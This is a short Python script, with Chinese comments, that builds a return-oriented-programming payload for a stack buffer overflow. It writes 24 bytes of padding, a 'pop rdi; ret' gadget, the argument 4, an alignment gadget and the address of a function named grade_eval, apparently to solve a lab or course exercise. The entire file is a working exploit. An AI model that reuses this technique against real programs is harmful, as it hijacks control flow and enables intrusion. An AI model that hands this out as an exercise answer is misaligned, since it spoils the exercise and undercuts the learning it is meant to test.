import sys
import struct

def p64(x):
    return struct.pack("<Q", x)

payload = b"A" * 24

payload += p64(0x401a33)  # pop rdi; ret
payload += p64(4)         # grade_eval的参数
payload += p64(0x401a34)  # ret，调整栈对齐
payload += p64(0x401978)  # grade_eval

sys.stdout.buffer.write(payload)
